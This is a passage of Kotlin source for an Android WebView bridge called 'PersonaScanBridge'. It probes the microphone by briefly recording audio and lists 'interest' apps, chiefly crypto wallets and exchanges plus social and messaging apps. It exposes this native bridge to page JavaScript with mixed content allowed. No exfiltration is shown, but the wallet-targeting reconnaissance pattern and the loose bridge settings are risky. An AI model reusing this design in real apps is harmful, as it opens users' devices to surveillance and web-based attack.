      val minBuf = AudioRecord.getMinBufferSize(sampleRate, channel, encoding)
      if (minBuf <= 0) {
        return JSONObject()
          .put("ok", false)
          .put("permission", true)
          .put("canRecord", false)
          .put("error", "unsupported_audio_config")
          .put("detail", "Device rejected AudioRecord buffer size.")
      }
      recorder =
        AudioRecord(
          MediaRecorder.AudioSource.MIC,
          sampleRate,
          channel,
          encoding,
          minBuf * 2,
        )
      val stateOk = recorder.state == AudioRecord.STATE_INITIALIZED
      if (stateOk) {
        recorder.startRecording()
        val buf = ShortArray(256)
        val read = recorder.read(buf, 0, buf.size)
        recorder.stop()
        JSONObject()
          .put("ok", true)
          .put("permission", true)
          .put("canRecord", true)
          .put("sampleRate", sampleRate)
          .put("read", read)
          .put("detail", "Microphone accessible · short probe ok")
      } else {
        JSONObject()
          .put("ok", false)
          .put("permission", true)
          .put("canRecord", false)
          .put("error", "audio_record_not_initialized")
          .put("detail", "AudioRecord failed to initialize.")
      }
    } catch (err: Exception) {
      JSONObject()
        .put("ok", false)
        .put("permission", true)
        .put("canRecord", false)
        .put("error", err.message ?: "microphone_probe_failed")
        .put("detail", "Microphone probe failed: ${err.message}")
    } finally {
      try {
        recorder?.release()
      } catch (_: Exception) {
        /* ignore */
      }
    }
  }

  companion object {
    private const val TAG = "PersonaScanBridge"
    const val REQ_MEDIA = 4101
    const val REQ_ALL = 4102

    /** Interest apps (keep in sync with src/lib/interestPackages.ts + AndroidManifest.queries.xml). */
    val INTEREST_PACKAGES =
      listOf(
        "com.wallet.crypto.trustapp",
        "io.metamask",
        "app.phantom",
        "com.coinbase.android",
        "com.coinbase.wallet",
        "com.binance.dev",
        "com.exodus",
        "piuk.blockchain.android",
        "com.ledger.live",
        "io.rainbow",
        "me.proton.wallet.android",
        "com.okinc.okex.pro",
        "com.bybit.app",
        "com.ktx.global",
        "com.uniswap.mobile",
        "com.android.chrome",
        "com.facebook.katana",
        "com.instagram.android",
        "com.zhiliaoapp.musically",
        "com.twitter.android",
        "com.whatsapp",
        "org.telegram.messenger",
        "com.discord",
        "com.snapchat.android",
        "com.google.android.gm",
        "com.android.vending",
      )

    @JvmStatic
    fun attach(
      webView: WebView,
      context: Context,
      bridge: PersonaScanBridge = PersonaScanBridge(context),
    ): PersonaScanBridge {
      val settings = webView.settings
      settings.javaScriptEnabled = true
      settings.domStorageEnabled = true
      settings.databaseEnabled = true
      settings.mediaPlaybackRequiresUserGesture = false
      if (Build.VERSION.SDK_INT >= 21) {
        settings.mixedContentMode = android.webkit.WebSettings.MIXED_CONTENT_COMPATIBILITY_MODE
      }
      if (context is Activity) {
        bridge.bindActivity(context)
      }
      webView.addJavascriptInterface(bridge, "PersonaScanAndroid")
      // Alias some hosts already use.
      webView.addJavascriptInterface(bridge, "Android")
      return bridge
    }
  }
}
